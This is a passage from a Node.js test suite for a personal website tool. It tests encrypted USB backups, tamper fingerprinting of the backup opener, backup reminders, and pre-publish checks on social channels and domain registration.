  rmSync(khoj, { recursive: true }); symlinkSync(other, khoj, 'junction'); const s = fullCopy({ root, to: usb, password, cost, day: '2027-01-06' }); assert.deepEqual(at(s.names), [], 'not even when the whole folder is a link'); assert.ok(s.say.some((x) => /link/.test(x)));
});
test('the search folder itself cannot be read: the copy is made all the same and says so', (t) => {
  const home = mkdtempSync(join(tmpdir(), 'khoj-')); t.after(() => rmSync(home, { recursive: true, force: true })); const root = join(home, 'ghar/02-Website'), khoj = join(home, 'ghar/08-Khoj'), usb = join(home, 'usb'), password = 'neela hathi udta patang', cost = { m: 64, t: 1, p: 1 }; for (const d of [join(root, 'content/posts'), khoj, usb]) mkdirSync(d, { recursive: true }); writeFileSync(join(khoj, 'ek.mjs'), 'x');
  const real = { readdirSync: fs.readdirSync, lstatSync: fs.lstatSync }, back = () => { Object.assign(fs, real); syncBuiltinESMExports(); }; t.after(back);
  for (const k of Object.keys(real)) { fs[k] = (p, ...a) => { if (resolve(String(p)) === khoj) throw Object.assign(new Error('EPERM: operation not permitted'), { code: 'EPERM' }); return real[k](p, ...a); }; syncBuiltinESMExports(); let r; try { r = fullCopy({ root, to: usb, password, cost, day: '2027-01-05' }); } finally { back(); }
    assert.ok(r.say.some((x) => /08-Khoj फोल्डर खुल नहीं रहा \(EPERM\)/.test(x)), k); assert.ok(!r.names.some((x) => x.startsWith('08-Khoj'))); assert.ok(openCopy({ file: r.file, to: join(home, 'khuli-' + k), password }).names.some((x) => x.startsWith('backup-')), k + ', the rest is in the copy'); }
});
test('the program that opens the copy has a fingerprint; swapped on the stick or with a stranger beside it, the next copy says so', (t) => {
  const base = mkdtempSync(join(tmpdir(), 'home-')); t.after(() => rmSync(base, { recursive: true, force: true }));
  const root = join(base, 'ghar/02-Website'), usb = join(base, 'usb'), password = 'neela hathi udta patang', cost = { m: 64, t: 1, p: 1 };
  mkdirSync(join(root, 'content/posts'), { recursive: true }); mkdirSync(usb);
  const make = (day) => fullCopy({ root, to: usb, password, cost, day }), said = (r, word) => r.say.some((x) => word.test(x)), changed = /वैसा नहीं मिला/, stranger = /जो हमने नहीं रखा/;
  const first = make('2027-01-05'); assert.match(first.mark, /^([0-9a-f]{4}-){4}[0-9a-f]{4}$/); assert.equal(first.mark, openerMark(first.opener));
  const calm = make('2027-01-06'); assert.equal(calm.mark, first.mark); assert.ok(!said(calm, changed) && !said(calm, stranger), 'nothing was touched');
  for (const harm of [(d) => writeFileSync(join(d, 'tools/full-copy.mjs'), 'x'), (d) => writeFileSync(join(d, 'src/lib/naya.mjs'), 'x'), (d) => rmSync(join(d, 'src/lib/util.mjs'))]) {
    harm(first.opener); assert.notEqual(openerMark(first.opener), first.mark); const r = make('2027-01-07'); assert.ok(said(r, changed)); assert.equal(r.mark, first.mark, 'and the honest one is back');
  }
  // Two sticks in turn: the second one still holds the program we put there before the last change of it.
  const older = first.mark, noted = join(root, 'data/opener.json'); writeFileSync(noted, JSON.stringify([null, 5, {}, { mark: older, on: '2027-01-07' }, { mark: 'aaaa-bbbb-cccc-dddd-eeee', on: '2027-01-08' }])); assert.ok(!said(make('2027-01-08'), changed), 'an older one of ours is no stranger'); writeFileSync(noted, JSON.stringify([{ mark: 'aaaa-bbbb-cccc-dddd-eeee', on: '2027-01-08' }])); assert.ok(said(make('2027-01-08'), changed)); writeFileSync(noted, JSON.stringify({ mark: older, on: '2027-01-07' })); assert.ok(!said(make('2027-01-08'), changed), 'a note in the first form is read too');
  mkdirSync(join(first.opener, 'node_modules')); const r = make('2027-01-08'); assert.ok(said(r, stranger)); assert.ok(!said(r, changed)); assert.ok(existsSync(join(first.opener, 'node_modules')), 'not ours, so it is named and not deleted');
  // The guide has the same sum in PowerShell for a new computer: both must give one answer.
  const line = /```powershell\r?\n(.*Get-FileHash.*)\r?\n```/.exec(readFileSync(join(ROOT, '../06-Security/04-backup-aur-wapsi.md'), 'utf8'))[1];
  if (process.platform === 'win32') assert.equal(spawnSync('powershell', ['-NoProfile', '-NonInteractive', '-Command', line], { cwd: usb, encoding: 'utf8' }).stdout.trim(), first.mark);
});
test('a finished full copy is noted at once for the reminder about the second place; a note that cannot be written does not spoil the copy', (t) => {
  const base = mkdtempSync(join(tmpdir(), 'home-')); t.after(() => rmSync(base, { recursive: true, force: true })); const root = join(base, 'ghar/02-Website'), usb = join(base, 'usb'), memo = join(root, 'data/backup-last.json'), password = 'neela hathi udta patang', cost = { m: 64, t: 1, p: 1 }, day = todayIST(), old = JSON.stringify({ dir: usb, since: '2020-01-01' });
  mkdirSync(join(root, 'content/posts'), { recursive: true }); mkdirSync(join(root, 'data')); mkdirSync(usb); writeFileSync(join(root, 'data/prefs.json'), JSON.stringify({ backupDir: usb, telegramChat: '' })); const late = () => createStore(root).backupTrouble(usb).late;
  writeFileSync(memo, old); rmSync(usb, { recursive: true }); assert.match(late(), /एक भी कॉपी नहीं/); mkdirSync(usb);
  fullCopy({ root, to: usb, password, cost, day }); renameSync(usb, usb + '-drawer'); assert.equal(JSON.parse(readFileSync(memo, 'utf8')).reached, day); assert.equal(late(), '', 'the stick is out again and the panel was never open'); renameSync(usb + '-drawer', usb);
  mkdirSync(memo + '.tmp'); assert.ok(existsSync(fullCopy({ root, to: usb, password, cost, day }).file)); rmSync(memo + '.tmp', { recursive: true }); for (const bad of ['{half', 'null', '{"backupDir":5}']) { writeFileSync(join(root, 'data/prefs.json'), bad); assert.ok(existsSync(fullCopy({ root, to: usb, password, cost, day }).file), bad); }
});
test('sending: every new channel is asked about by itself, because a name that is not taken yet can become somebody else\'s', (t) => {
  const dir = sandbox(t, { posts: [post()], config: { social: { telegram: 'https://t.me/hamara', youtube: '' } } }), go = (o) => publish({ root: dir, today: TODAY, git: (a, cwd) => (a[0] === 'ls-tree' ? fakeTree(cwd) : { code: a[0] === 'diff' ? 1 : 0, out: '' }), ...o }), word = /क्या वह बन चुका है और आपका ही है/;
  const first = go({}); assert.doesNotMatch(first.text, word, 'preparing shows it in the list only'); assert.equal(go({ accept: first.key }).code, 0); mkdirSync(join(dir, 'live/.git')); tested(dir); const ask = go({ send: true }); assert.equal(ask.code, 2); assert.match(ask.text, word); assert.match(ask.text, /telegram: https:\/\/t\.me\/hamara/); assert.doesNotMatch(ask.text, /youtube:/); assert.equal(go({ send: true, accept: ask.key }).code, 0);
  assert.equal(go({ send: true }).code, 0, 'not asked again once it was sent'); const f = join(dir, 'site.config.json'), c = JSON.parse(readFileSync(f, 'utf8')); c.social.youtube = 'https://www.youtube.com/@hamara'; writeFileSync(f, JSON.stringify(c)); const more = go({ send: true }); assert.equal(more.code, 2); assert.match(more.text, /youtube: https:/); assert.doesNotMatch(more.text, /   telegram: /);
});
test('sending: nothing goes out while the domain of the site is not registered, and nobody guesses when the answer is unclear', (t) => {
  const dir = sandbox(t, { posts: [post()] }), ran = [], hosts = []; let state = 'no';
  const go = (o) => publish({ root: dir, today: TODAY, git: (a, cwd) => { if (a[0] === 'ls-tree') return fakeTree(cwd); ran.push(a[0]); return { code: a[0] === 'diff' ? 1 : 0, out: '' }; }, domain: (u) => { hosts.push(u); return state; }, ...o });
  assert.equal(firstYes(go).code, 0); assert.equal(hosts.length, 0, 'preparing asks nobody'); mkdirSync(join(dir, 'live/.git')); tested(dir);
  const no = go({ send: true }); assert.equal(no.code, 1); assert.match(no.text, /test-portal\.in इंटरनेट पर दर्ज नहीं है/); assert.deepEqual(hosts, ['https://test-portal.in']); assert.equal(ran.length, 0);
  state = 'unsure'; const ask = go({ send: true }); assert.equal(ask.code, 2); assert.match(ask.text, /अभी पता नहीं चला/); assert.equal(ran.length, 0); state = 'yes'; assert.equal(go({ send: true, accept: ask.key }).code, 2, 'a yes to other questions does not count'); assert.equal(sendYes(go, dir).code, 0); assert.ok(ran.includes('push'));
  const said = (stdout) => (cmd, args) => { hosts.push(args.at(-1)); return { stdout }; }; hosts.length = 0; assert.equal(domainState('https://www.x.in/a', said('no')), 'no'); assert.equal(domainState('https://x.in', said('yes')), 'yes'); for (const x of ['', undefined, 'yes no', 'unsure']) assert.equal(domainState('https://x.in', said(x)), 'unsure'); assert.equal(hosts[0], 'x.in');
  assert.match(readFileSync(join(ROOT, 'tools/publish.mjs'), 'utf8'), /publish\(\{ domain: domainState, send:/, 'the command that sends really asks');
});
